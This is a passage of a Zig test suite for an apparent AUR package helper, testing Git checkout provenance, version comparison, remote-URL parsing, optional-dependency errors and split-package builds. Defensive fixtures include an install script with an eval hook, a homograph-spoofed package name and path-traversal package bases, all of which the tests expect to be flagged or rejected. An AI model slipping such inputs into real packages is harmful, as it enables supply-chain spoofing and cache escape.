        try std.testing.expectError(error.BuildFailed, result);
        try std.testing.expectEqual(@as(usize, 1), capture.failures);
        try std.testing.expect(capture.named_status);
        try std.testing.expect(capture.batch_subject);
        try std.testing.expect(manager.alpm.is_package_installed("first"));
        try std.testing.expect(!manager.alpm.is_package_installed("second"));
    }
}

test "custom AUR base fetches PKGBUILDs from its Git checkout" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);

    try createSplitAurFixtureRepository(
        allocator,
        io,
        paths.remote_root,
        "demo-suite",
        &.{ "demo-cli", "demo-docs" },
    );
    try createAurFixtureRepository(allocator, io, paths.remote_root, "plain", null);

    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    try std.testing.expect(!manager.usesOfficialAur());

    // Split-package names resolve to their package base and PKGBUILDs come
    // from the Git checkout rather than the official cgit endpoint.
    _ = try manager.cachePkgbase("demo-cli", "demo-suite");
    const split_pkgbuild = (try manager.fetchPkgbuild("demo-cli")).?;
    defer allocator.free(split_pkgbuild);
    try std.testing.expect(std.mem.indexOf(u8, split_pkgbuild, "'demo-cli' 'demo-docs'") != null);

    _ = try manager.cachePkgbase("plain", "plain");
    const plain_pkgbuild = (try manager.fetchPkgbuild("plain")).?;
    defer allocator.free(plain_pkgbuild);
    try std.testing.expect(std.mem.indexOf(u8, plain_pkgbuild, "pkgname=plain") != null);

    const checkout = try std.fs.path.join(allocator, &.{ paths.cache_root, "demo-suite", "PKGBUILD" });
    defer allocator.free(checkout);
    try std.Io.Dir.cwd().access(io, checkout, .{});
}

test "custom AUR base PKGBUILD failures stay actionable" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);

    // A repository without a PKGBUILD still clones but fails retrieval with a
    // distinct error instead of a silent `null`.
    const remote = try std.fs.path.join(allocator, &.{ paths.remote_root, "empty.git" });
    defer allocator.free(remote);
    const keep_path = try std.fs.path.join(allocator, &.{ remote, ".keep" });
    defer allocator.free(keep_path);
    try std.Io.Dir.cwd().createDirPath(io, remote);
    try writeFixtureFile(io, keep_path, "", false);
    try runFixtureCommand(allocator, io, &.{ "git", "init" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.email", "shelly-tests@example.invalid" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.name", "Shelly Tests" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "add", ".keep" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "fixture" }, remote);

    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    _ = try manager.cachePkgbase("empty", "empty");
    try std.testing.expectError(error.AurPkgbuildMissing, manager.fetchPkgbuild("empty"));

    // A package base that cannot be cloned at all surfaces as a Git failure.
    _ = try manager.cachePkgbase("missing-repo", "missing-repo");
    try std.testing.expectError(error.AurGitCheckoutFailed, manager.fetchPkgbuild("missing-repo"));
}

test "custom AUR base ignores unverified cached SRCINFO provenance" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);

    // A cached .SRCINFO without matching Git provenance must not be trusted
    // while a custom base is active.
    const stale = try std.fs.path.join(allocator, &.{ paths.cache_root, "stale-suite" });
    defer allocator.free(stale);
    const srcinfo_path = try std.fs.path.join(allocator, &.{ stale, ".SRCINFO" });
    defer allocator.free(srcinfo_path);
    try std.Io.Dir.cwd().createDirPath(io, stale);
    try writeFixtureFile(
        io,
        srcinfo_path,
        "pkgbase = stale-suite\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = any\npkgname = stale-cli\n",
        false,
    );

    {
        var custom_manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        defer custom_manager.deinit();
        try std.testing.expect((try custom_manager.tryResolveFromSrcinfo("stale-cli")) == null);
    }

    // The same cache stays trusted for the official base, which has no
    // provenance ambiguity between services.
    var official_manager = try initFixtureAurManager(allocator, &paths, "https://aur.archlinux.org");
    defer official_manager.deinit();
    const trusted = (try official_manager.tryResolveFromSrcinfo("stale-cli")).?;
    defer allocator.free(trusted);
    try std.testing.expectEqualStrings("stale-suite", trusted);
}

test "endpoint switching replaces a checkout with a mismatched origin" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);

    const first_root = try std.fs.path.join(allocator, &.{ paths.root, "service-one" });
    defer allocator.free(first_root);
    const second_root = try std.fs.path.join(allocator, &.{ paths.root, "service-two" });
    defer allocator.free(second_root);
    try std.Io.Dir.cwd().createDirPath(io, first_root);
    try std.Io.Dir.cwd().createDirPath(io, second_root);
    try createAurFixtureRepository(allocator, io, first_root, "demo", null);
    try createAurFixtureRepository(allocator, io, second_root, "demo", null);

    const checkout = try std.fs.path.join(allocator, &.{ paths.cache_root, "demo" });
    defer allocator.free(checkout);

    {
        var manager = try initFixtureAurManager(allocator, &paths, first_root);
        defer manager.deinit();
        _ = try manager.cachePkgbase("demo", "demo");
        try std.testing.expect(try manager.downloadPackage("demo"));
        try std.testing.expect(try manager.checkoutOriginMatchesBase(checkout, "demo"));
    }

    // Switching the configured service re-clones the checkout because its
    // origin still points at the first service; the replacement is verified
    // against the new expected remote rather than trusted blindly.
    {
        var manager = try initFixtureAurManager(allocator, &paths, second_root);
        defer manager.deinit();
        _ = try manager.cachePkgbase("demo", "demo");
        try std.testing.expect(try manager.downloadPackage("demo"));
        try std.testing.expect(try manager.checkoutOriginMatchesBase(checkout, "demo"));
    }

    const first_remote = try endpoints.gitRemoteUrl(allocator, first_root, "demo");
    defer allocator.free(first_remote);
    const second_remote = try endpoints.gitRemoteUrl(allocator, second_root, "demo");
    defer allocator.free(second_remote);
    try std.testing.expect(!std.mem.eql(u8, first_remote, second_remote));
}

test "endpoint switching does not trust the previous service checkout" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);

    const first_root = try std.fs.path.join(allocator, &.{ paths.root, "service-one" });
    defer allocator.free(first_root);
    try std.Io.Dir.cwd().createDirPath(io, first_root);
    try createAurFixtureRepository(allocator, io, first_root, "demo", null);

    {
        var manager = try initFixtureAurManager(allocator, &paths, first_root);
        defer manager.deinit();
        _ = try manager.cachePkgbase("demo", "demo");
        try std.testing.expect(try manager.downloadPackage("demo"));
    }

    // A manager configured for a different service must not resolve package
    // bases through the previous service's checkout: origin parsing fails and
    // resolution falls through to the configured RPC.
    const second_root = try std.fs.path.join(allocator, &.{ paths.root, "service-two" });
    defer allocator.free(second_root);
    try std.Io.Dir.cwd().createDirPath(io, second_root);
    var manager = try initFixtureAurManager(allocator, &paths, second_root);
    defer manager.deinit();
    try std.testing.expect((try manager.tryResolveFromGitRemote("demo")) == null);
    try std.testing.expect((try manager.tryResolveFromSrcinfo("demo")) == null);
}

test "PKGBUILD validation combines post-install and homograph findings" {
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    try temporary.dir.writeFile(std.testing.io, .{
        .sub_path = "demo.install",
        .data = "post_install() { eval echo bad; }\n",
    });
    const base_directory = try temporary.dir.realPathFileAlloc(std.testing.io, ".", std.testing.allocator);
    defer std.testing.allocator.free(base_directory);
    var results = try validatePkgbuild(
        std.testing.allocator,
        std.testing.io,
        "pkgname='dеmo'\npkgver=1\npkgrel=1\narch=('any')\ninstall=demo.install\n",
        base_directory,
    );
    defer results.deinit(std.testing.allocator);
    try std.testing.expect(results.scripts.has_findings);
    try std.testing.expect(results.homograph.has_findings);
    const flattened = try results.flatten(std.testing.allocator);
    defer std.testing.allocator.free(flattened);
    try std.testing.expect(flattened.len >= 2);
}

test "installed AUR metadata uses local version and install reason" {
    const payload =
        \\{"version":5,"type":"info","resultcount":1,"results":[{
        \\"Name":"demo","PackageBase":"demo","Version":"2.0-1"
        \\}]}
    ;
    var response = try models.Response.parse(std.testing.allocator, payload);
    defer response.deinit(std.testing.allocator);
    try applyInstalledState(std.testing.allocator, response.results, &.{.{
        .name = "demo",
        .version = "1.0-1",
        .explicit = true,
    }});
    try std.testing.expectEqualStrings("1.0-1", response.results[0].version);
    try std.testing.expect(response.results[0].explicit);
}

test "AUR update projection compares remote and installed versions" {
    const payload =
        \\{"version":5,"type":"info","resultcount":2,"results":[
        \\{"Name":"newer","PackageBase":"newer","Version":"2.0-1","Description":"update"},
        \\{"Name":"same","PackageBase":"same","Version":"1.0-1"}
        \\]}
    ;
    var response = try models.Response.parse(std.testing.allocator, payload);
    defer response.deinit(std.testing.allocator);
    const updates = try collectVersionUpdates(std.testing.allocator, &.{
        .{ .name = "newer", .version = "1.0-1", .explicit = true },
        .{ .name = "same", .version = "1.0-1", .explicit = false },
    }, response.results);
    defer models.Update.deinitSlice(std.testing.allocator, updates);
    try std.testing.expectEqual(@as(usize, 1), updates.len);
    try std.testing.expectEqualStrings("newer", updates[0].name);
    try std.testing.expectEqualStrings("1.0-1", updates[0].version);
    try std.testing.expectEqualStrings("2.0-1", updates[0].new_version);
}

test "AUR update projection compares remote and installed versions using libalpm epoch semantics" {
    const allocator = std.testing.allocator;
    const payload =
        \\{"version":5,"type":"info","resultcount":1,"results":[
        \\{"Name":"epoch-fixture","PackageBase":"epoch-fixture","Version":"4.1.13.9-1"}
        \\]}
    ;
    var response = try models.Response.parse(allocator, payload);
    defer response.deinit(allocator);
    const cases = [_]struct { installed: []const u8, needs_update: bool }{
        .{ .installed = ":4.1.13.9-1", .needs_update = false },
        .{ .installed = "0:4.1.13.9-1", .needs_update = false },
        .{ .installed = ":4.1.13.9-2", .needs_update = false },
        .{ .installed = ":4.1.13.8-1", .needs_update = true },
        .{ .installed = "1:4.1.13.8-1", .needs_update = false },
    };
    for (cases) |case| {
        const updates = try collectVersionUpdates(allocator, &.{
            .{ .name = "epoch-fixture", .version = case.installed, .explicit = true },
        }, response.results);
        defer models.Update.deinitSlice(allocator, updates);
        try std.testing.expectEqual(@as(usize, if (case.needs_update) 1 else 0), updates.len);
        if (case.needs_update) {
            try std.testing.expectEqualStrings(case.installed, updates[0].version);
            try std.testing.expectEqualStrings("4.1.13.9-1", updates[0].new_version);
        }
    }
}

test "AUR git remote and VCS suffix parsing mirror the C# manager" {
    const official = "https://aur.archlinux.org";
    const package_base = (try parseAurGitRemote(std.testing.allocator, official, "https://aur.archlinux.org/split-base.git\n")).?;
    defer std.testing.allocator.free(package_base);
    try std.testing.expectEqualStrings("split-base", package_base);
    try std.testing.expect((try parseAurGitRemote(std.testing.allocator, official, "ssh://aur@aur.archlinux.org/demo.git")) == null);
    try std.testing.expect(isVcsPackage("demo-GIT"));
    try std.testing.expect(!isVcsPackage("demo"));
    try std.testing.expect(hasNoBinRemapSuffix("demo-bin"));
}

test "unsafe package bases cannot escape the AUR cache" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();

    try std.testing.expectError(error.InvalidAurPackageBase, manager.cachePkgbase("demo", "../outside"));
    try std.testing.expectError(error.InvalidAurPackageBase, manager.cachePath("/absolute"));
    try std.testing.expectError(error.InvalidAurPackageBase, manager.downloadPackageBase("nested/path"));
}

test "AUR git remote parsing honors the configured base boundary" {
    const allocator = std.testing.allocator;
    const base = "https://host/atoll";
    const demo = (try parseAurGitRemote(allocator, base, "https://host/atoll/demo.git")).?;
    defer allocator.free(demo);
    try std.testing.expectEqualStrings("demo", demo);
    const trailing = (try parseAurGitRemote(allocator, base, "https://host/atoll/demo.git/\n")).?;
    defer allocator.free(trailing);
    try std.testing.expectEqualStrings("demo", trailing);

    // Adjacent hosts and path prefixes must not leak across the boundary.
    try std.testing.expect((try parseAurGitRemote(allocator, base, "https://host/atoll2/demo.git")) == null);
    try std.testing.expect((try parseAurGitRemote(allocator, base, "https://host/demo.git")) == null);
    // Empty, root-only, and nested package paths are rejected.
    try std.testing.expect((try parseAurGitRemote(allocator, base, "https://host/atoll")) == null);
    try std.testing.expect((try parseAurGitRemote(allocator, base, "https://host/atoll/.git")) == null);
    try std.testing.expect((try parseAurGitRemote(allocator, base, "https://host/atoll/nested/demo.git")) == null);

    // Local filesystem fixture roots parse the same way.
    const local = (try parseAurGitRemote(allocator, "/tmp/remote-root", "/tmp/remote-root/demo.git")).?;
    defer allocator.free(local);
    try std.testing.expectEqualStrings("demo", local);
    try std.testing.expect((try parseAurGitRemote(allocator, "/tmp/remote-root", "/tmp/remote-rootx/demo.git")) == null);
}

test "helper cache identity recognizes installed split-package members" {
    const package_names = [_][]const u8{ "demo-cli", "demo-ui" };
    try std.testing.expect(cloneIdentityMatches("demo-suite", &package_names, "demo-ui"));
    try std.testing.expect(cloneIdentityMatches("demo-suite", &package_names, "demo-suite"));
    try std.testing.expect(!cloneIdentityMatches("demo-suite", &package_names, "unrelated"));
}

test "AUR optional dependency failures warn once and restore required reporting" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    const cases = [_]struct { failure: ?anyerror = null, payload: ?[]const u8 = null, expected_calls: usize }{
        .{ .failure = error.Timeout, .expected_calls = 2 },
        .{ .failure = error.AurHttpStatus, .expected_calls = 2 },
        .{ .payload = "invalid json", .expected_calls = 2 },
        .{ .expected_calls = 4 }, // Valid empty results: no provider.
        .{ .failure = error.Cancelled, .expected_calls = 1 },
        .{ .failure = error.OutOfMemory, .expected_calls = 1 },
    };
    for (cases) |case| {
        var fixture = try createAurManagerFixturePaths(allocator, io);
        defer fixture.deinit(allocator);
        var manager = try initFixtureAurManager(allocator, &fixture, fixture.remote_root);
        defer manager.deinit();
        var service = rpc.TestService{ .failure = case.failure, .payload = case.payload };
        service.install(&manager.aur_client);
        var context = operation_api.OperationContext.init(allocator, io);
        defer context.deinit();
        manager.setOperationContext(&context);
        defer manager.setOperationContext(null);
        const Capture = struct {
            warnings: usize = 0,
            fatal: usize = 0,
            named: bool = true,
            fn event(data: ?*anyopaque, value: operation_api.Event) void {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                if (value == .failure) {
                    const failure = value.failure;
                    if (failure.recoverable) {
                        self.warnings += 1;
                        self.named = self.named and std.mem.indexOf(u8, failure.message, "editor-bin") != null and
                            std.mem.indexOf(u8, failure.message, "optional-") != null;
                    } else self.fatal += 1;
                }
            }
        };
        var capture: Capture = .{};
        _ = try context.subscribe(.{ .function = Capture.event, .data = &capture });
        var parent = OperationScope.init(manager, .update, "editor-bin");
        parent.attach();
        defer parent.finish(.success);
        const result = manager.installSelectedOptionalDependencies("editor-bin", &.{ "optional-one", "optional-two" });
        const fatal = if (case.failure) |failure| failure == error.Cancelled or failure == error.OutOfMemory else false;
        if (fatal) {
            try std.testing.expectError(case.failure.?, result);
            try std.testing.expect(capture.fatal > 0);
            try std.testing.expectEqual(@as(usize, 0), capture.warnings);
        } else {
            try result;
            try std.testing.expectEqual(@as(usize, 0), capture.fatal);
            try std.testing.expectEqual(@as(usize, 2), capture.warnings);
            try std.testing.expect(capture.named);
        }
        try std.testing.expectEqual(case.expected_calls, service.calls);
        try std.testing.expect(!manager.skip_optional_dependency_prompt);
        try std.testing.expect(manager.dispatcher.operation == &parent.operation.?);
        try std.testing.expect(manager.alpm.dispatcher.operation == &parent.operation.?);
        try std.testing.expect(manager.aur_client.parent_operation == &parent.operation.?);
        try std.testing.expect(parent.operation.?.recoverable_errors == null);
        const previous_fatal = capture.fatal;
        service.failure = error.Timeout;
        service.payload = null;
        try std.testing.expectError(error.AurRpcLookupFailed, manager.aur_client.findProviders("required"));
        try std.testing.expectEqual(previous_fatal + 1, capture.fatal);
    }
}

test "AUR optional dependency failures preserve an installed upgrade and propagate fatal errors" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    const cases = [_]struct { failure: ?anyerror = null, native_failure: bool = false }{
        .{ .failure = error.Timeout },
        .{ .failure = error.Cancelled },
        .{ .failure = error.OutOfMemory },
        .{}, // Optional build fails; the next optional package still installs.
        .{ .native_failure = true }, // Optional native transaction fails.
    };
    for (cases) |case| {
        const failure = case.failure;
        var fixture = try createAurManagerFixturePaths(allocator, io);
        defer fixture.deinit(allocator);
        try seedNeededInstalledPackage(allocator, io, fixture.root, "editor-bin", "0-1");
        try fixture.temporary.dir.writeFile(io, .{ .sub_path = "db/local/editor-bin-0-1/files", .data = "%FILES%\n\n" });
        try createAurFixtureRepository(allocator, io, fixture.remote_root, "editor-bin", null);
        if (failure == null) {
            try createAurFixtureRepository(allocator, io, fixture.remote_root, "optional-one", null);
            try createAurFixtureRepository(allocator, io, fixture.remote_root, "optional-two", null);
        }
        const remote = try std.fs.path.join(allocator, &.{ fixture.remote_root, "editor-bin.git" });
        defer allocator.free(remote);
        const pkgbuild = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
        defer allocator.free(pkgbuild);
        try writeFixtureFile(io, pkgbuild, "pkgname=editor-bin\npkgver=1\npkgrel=1\narch=('any')\noptdepends=('optional-one: first tool' 'optional-two: second tool')\npackage() { :; }\n", false);
        try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD" }, remote);
        try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "optional dependencies" }, remote);
        const makepkg = try std.fs.path.join(allocator, &.{ fixture.root, "makepkg" });
        defer allocator.free(makepkg);
        const script = try std.fmt.allocPrint(allocator,
            \\#!/bin/sh
            \\set -eu
            \\fixture_name=$(sed -n 's/^pkgname=//p' PKGBUILD)
            \\printf 'pkgname = %s\npkgver = 1-1\npkgdesc = optional fixture\nbuilddate = 1700000000\npackager = Shelly Tests\nsize = 0\narch = any\n' "$fixture_name" > .PKGINFO
            \\if [ "$fixture_name" = optional-one ]; then {s}; fi
            \\tar -czf "$fixture_name-1-1-any.pkg.tar.gz" .PKGINFO
            \\rm .PKGINFO
            \\
        , .{if (case.native_failure) "printf 'depend = missing-required\\n' >> .PKGINFO" else "exit 1"});
        defer allocator.free(script);
        try writeFixtureFile(io, makepkg, script, true);
        var manager = try Manager.init(allocator, fixture.environ, .{
            .config_path = fixture.config_path,
            .cache_root = fixture.cache_root,
            .aur_git_base_url = fixture.remote_root,
            .makepkg_command = makepkg,
            .shellybuild_configuration_paths = .{ .system = fixture.shellybuild_system_path, .user = fixture.shellybuild_user_path },
        });
        defer manager.deinit();
        manager.alpm.disable_transaction_hooks();
        var service = rpc.TestService{ .packages = &.{
            .{ .Name = "editor-bin", .PackageBase = "editor-bin" },
            .{ .Name = "optional-one", .PackageBase = "optional-one" },
            .{ .Name = "optional-two", .PackageBase = "optional-two" },
        } };
        service.install(&manager.aur_client);
        var context = operation_api.OperationContext.init(allocator, io);
        defer context.deinit();
        manager.setOperationContext(&context);
        defer manager.setOperationContext(null);
        const Capture = struct {
            service: *rpc.TestService,
            failure: ?anyerror,
            installed: bool = false,
            calls_before_optional: usize = 0,
            warnings: usize = 0,
            fatal: usize = 0,
            completion: ?operation_api.CompletionStatus = null,
            fn info(data: ?*anyopaque, args: events.InformationalArgs) void {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                if (args.event_type == .aur_install_done and std.mem.eql(u8, args.package_name orelse "", "editor-bin")) {
                    self.installed = true;
                    self.calls_before_optional = self.service.calls;
                    self.service.failure = self.failure;
                }
            }
            fn answer(_: ?*anyopaque, _: operation_api.Question) operation_api.QuestionResponse {
                return .accepted;
            }
            fn event(data: ?*anyopaque, value: operation_api.Event) void {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                switch (value) {
                    .failure => |err| {
                        if (err.recoverable) self.warnings += 1 else self.fatal += 1;
                    },
                    .completed => |completed| {
                        if (completed.envelope.parent_id == null and completed.envelope.backend == .aur)
                            self.completion = completed.status;
                    },
                    else => {},
                }
            }
        };
        var capture: Capture = .{ .service = &service, .failure = failure };
        _ = try manager.dispatcher.addInformationalHandler(.{ .function = Capture.info, .data = &capture });
        _ = try context.subscribe(.{ .function = Capture.event, .data = &capture });
        context.setQuestionHandler(.{ .function = Capture.answer });
        const result = manager.updatePackages(&.{"editor-bin"});
        if (failure == null) {
            try result;
            try std.testing.expectEqual(@as(usize, 1), capture.warnings);
            try std.testing.expectEqual(@as(usize, 0), capture.fatal);
            try std.testing.expectEqual(operation_api.CompletionStatus.success, capture.completion.?);
            try std.testing.expect(!manager.alpm.is_package_installed("optional-one"));
            try std.testing.expect(manager.alpm.is_package_installed("optional-two"));
        } else if (failure.? == error.Timeout) {
            try result;
            try std.testing.expectEqual(@as(usize, 2), capture.warnings);
            try std.testing.expectEqual(@as(usize, 0), capture.fatal);
            try std.testing.expectEqual(operation_api.CompletionStatus.success, capture.completion.?);
            try std.testing.expectEqual(capture.calls_before_optional + 2, service.calls);
        } else {
            try std.testing.expectError(failure.?, result);
            try std.testing.expect(capture.fatal > 0);
            try std.testing.expectEqual(capture.calls_before_optional + 1, service.calls);
        }
        try std.testing.expect(capture.installed);
        var installed = (try manager.alpm.get_single_installed_package("editor-bin")).?;
        defer installed.deinit(allocator);
        try std.testing.expectEqualStrings("1-1", installed.version().?);
    }
}

test "AUR optional dependency prompts identify their package" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    const root = try temporary.dir.realPathFileAlloc(io, ".", allocator);
    defer allocator.free(root);

    const cache_root = try std.fs.path.join(allocator, &.{ root, "cache" });
    defer allocator.free(cache_root);
    const alpm_root = try std.fs.path.join(allocator, &.{ root, "alpm-root" });
    defer allocator.free(alpm_root);
    const db_path = try std.fs.path.join(allocator, &.{ root, "db" });
    defer allocator.free(db_path);
    const package_cache = try std.fs.path.join(allocator, &.{ root, "packages" });
    defer allocator.free(package_cache);
    const shellybuild_system_path = try std.fs.path.join(allocator, &.{ root, "missing-system-shellybuild.conf" });
    defer allocator.free(shellybuild_system_path);
    const shellybuild_user_path = try std.fs.path.join(allocator, &.{ root, "missing-user-shellybuild.conf" });
    defer allocator.free(shellybuild_user_path);
    try std.Io.Dir.cwd().createDirPath(io, cache_root);
    try std.Io.Dir.cwd().createDirPath(io, alpm_root);
    try std.Io.Dir.cwd().createDirPath(io, db_path);
    try std.Io.Dir.cwd().createDirPath(io, package_cache);

    const config_path = try std.fs.path.join(allocator, &.{ root, "pacman.conf" });
    defer allocator.free(config_path);
    const config = try std.fmt.allocPrint(
        allocator,
        "[options]\nArchitecture = auto\nSigLevel = Never\nRootDir = {s}\nDBPath = {s}\nCacheDir = {s}\n",
        .{ alpm_root, db_path, package_cache },
    );
    defer allocator.free(config);
    try writeFixtureFile(io, config_path, config, false);

    var manager = try Manager.init(allocator, std.testing.environ, .{
        .config_path = config_path,
        .cache_root = cache_root,
        .shellybuild_configuration_paths = .{
            .system = shellybuild_system_path,
            .user = shellybuild_user_path,
        },
    });
    defer manager.deinit();

    const expected_prompts = [_][]const u8{
        "Select optional dependencies for editor-git",
        "Select optional dependencies for media-player-bin",
    };
    const Capture = struct {
        expected_prompts: []const []const u8,
        calls: usize = 0,
        prompts_match: bool = true,

        fn answer(data: ?*anyopaque, question: events.QuestionArgs) events.QuestionResponse {
            const self: *@This() = @ptrCast(@alignCast(data.?));
            if (question.question_type != .select_optional_dependencies or
                self.calls >= self.expected_prompts.len or
                !std.mem.eql(u8, question.question, self.expected_prompts[self.calls]))
            {
                self.prompts_match = false;
            }
            self.calls += 1;
            return .{};
        }
    };
    var capture = Capture{ .expected_prompts = &expected_prompts };
    manager.dispatcher.setQuestionHandler(.{
        .function = Capture.answer,
        .data = &capture,
    });

    var editor_options = [_][]const u8{"editor-docs: Offline documentation"};
    var editor_info = PkgbuildInfo{
        .opt_depends = editor_options[0..],
        .variables = std.StringHashMap([]const u8).init(allocator),
        .local_source_contents = std.StringHashMap([]const u8).init(allocator),
    };
    defer editor_info.variables.deinit();
    defer editor_info.local_source_contents.deinit();
    const editor_selected = try manager.selectOptionalDependencies("editor-git", &editor_info);
    defer allocator.free(editor_selected);

    var player_options = [_][]const u8{"media-codecs: Additional codec support"};
    var player_info = PkgbuildInfo{
        .opt_depends = player_options[0..],
        .variables = std.StringHashMap([]const u8).init(allocator),
        .local_source_contents = std.StringHashMap([]const u8).init(allocator),
    };
    defer player_info.variables.deinit();
    defer player_info.local_source_contents.deinit();
    const player_selected = try manager.selectOptionalDependencies("media-player-bin", &player_info);
    defer allocator.free(player_selected);

    try std.testing.expectEqual(expected_prompts.len, capture.calls);
    try std.testing.expect(capture.prompts_match);
}

test "prepared non-chroot split package builds use the custom builder" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    const root = try temporary.dir.realPathFileAlloc(io, ".", allocator);
    defer allocator.free(root);

    const remote_root = try std.fs.path.join(allocator, &.{ root, "remotes" });
    defer allocator.free(remote_root);
    const cache_root = try std.fs.path.join(allocator, &.{ root, "cache" });
    defer allocator.free(cache_root);
    const alpm_root = try std.fs.path.join(allocator, &.{ root, "alpm-root" });
    defer allocator.free(alpm_root);
    const db_path = try std.fs.path.join(allocator, &.{ root, "db" });
    defer allocator.free(db_path);
    const package_cache = try std.fs.path.join(allocator, &.{ root, "packages" });
    defer allocator.free(package_cache);
    const shellybuild_system_path = try std.fs.path.join(allocator, &.{ root, "missing-system-shellybuild.conf" });
    defer allocator.free(shellybuild_system_path);
    const shellybuild_user_path = try std.fs.path.join(allocator, &.{ root, "missing-user-shellybuild.conf" });
    defer allocator.free(shellybuild_user_path);
    try std.Io.Dir.cwd().createDirPath(io, remote_root);
    try std.Io.Dir.cwd().createDirPath(io, cache_root);
    try std.Io.Dir.cwd().createDirPath(io, alpm_root);
    try std.Io.Dir.cwd().createDirPath(io, db_path);
    try std.Io.Dir.cwd().createDirPath(io, package_cache);

    const names = [_][]const u8{ "demo-cli", "demo-docs" };
    try createSplitAurFixtureRepository(allocator, io, remote_root, "demo-suite", &names);

    const config_path = try std.fs.path.join(allocator, &.{ root, "pacman.conf" });
    defer allocator.free(config_path);
    const config = try std.fmt.allocPrint(
        allocator,
        "[options]\nArchitecture = auto\nSigLevel = Never\nRootDir = {s}\nDBPath = {s}\nCacheDir = {s}\n",
        .{ alpm_root, db_path, package_cache },
    );
    defer allocator.free(config);
    try writeFixtureFile(io, config_path, config, false);

    var manager = try Manager.init(allocator, std.testing.environ, .{
        .config_path = config_path,
        .cache_root = cache_root,
        .aur_git_base_url = remote_root,
        .shellybuild_configuration_paths = .{
            .system = shellybuild_system_path,
            .user = shellybuild_user_path,
        },
    });
    defer manager.deinit();
    _ = try manager.cachePkgbase("demo-cli", "demo-suite");
    _ = try manager.cachePkgbase("demo-docs", "demo-suite");

    const Approval = struct {
        fn answer(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
            return true;
        }
    };
    manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer });

    var prepared = try manager.preparePackageForBuild("demo-cli", null);
    defer prepared.deinit(allocator);
    const artifacts = try manager.buildPreparedPackage(&prepared, &names, false);
    defer package_builder.deinitArtifacts(allocator, artifacts);

    try std.testing.expectEqual(@as(usize, 2), artifacts.len);
    try std.testing.expectEqualStrings("demo-cli", artifacts[0].package_name);
    try std.testing.expectEqualStrings("demo-docs", artifacts[1].package_name);
    try std.testing.expect(std.mem.endsWith(u8, artifacts[0].path, "demo-cli-1-1-any.pkg.tar.zst"));
    try std.testing.expect(std.mem.endsWith(u8, artifacts[1].path, "demo-docs-1-1-any.pkg.tar.zst"));
    try std.Io.Dir.cwd().access(io, artifacts[0].path, .{});
    try std.Io.Dir.cwd().access(io, artifacts[1].path, .{});
}

test "non-historical split builds run every member and return only requested artifacts" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);

    // demo-cli stages files into $srcdir/root; demo-docs depends on that side
    // effect (mirrors lib32-gstreamer). Requesting only demo-docs must still
    // run demo-cli's package function first, in pkgname order.
    const remote = try std.fs.path.join(allocator, &.{ paths.remote_root, "demo-suite.git" });
    defer allocator.free(remote);
    try std.Io.Dir.cwd().createDirPath(io, remote);
    const pkgbuild_path = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
    defer allocator.free(pkgbuild_path);
    try writeFixtureFile(io, pkgbuild_path,
        \\pkgname=(demo-cli demo-docs)
        \\pkgver=1
        \\pkgrel=1
        \\arch=('any')
        \\package_demo-cli() {
        \\  mkdir -p "$srcdir/root/usr"
        \\  printf 'cli\n' > "$srcdir/root/usr/cli.txt"
        \\  install -Dm644 "$srcdir/root/usr/cli.txt" "$pkgdir/usr/cli.txt"
        \\}
        \\package_demo-docs() {
        \\  cd root
        \\  install -Dm644 usr/cli.txt "$pkgdir/usr/docs.txt"
        \\}
        \\
    , false);
    const srcinfo_path = try std.fs.path.join(allocator, &.{ remote, ".SRCINFO" });
    defer allocator.free(srcinfo_path);
    try writeFixtureFile(io, srcinfo_path, "pkgbase = demo-suite\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = any\npkgname = demo-cli\npkgname = demo-docs\n", false);
    try runFixtureCommand(allocator, io, &.{ "git", "init" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.email", "shelly-tests@example.invalid" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.name", "Shelly Tests" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD", ".SRCINFO" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "fixture" }, remote);

    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
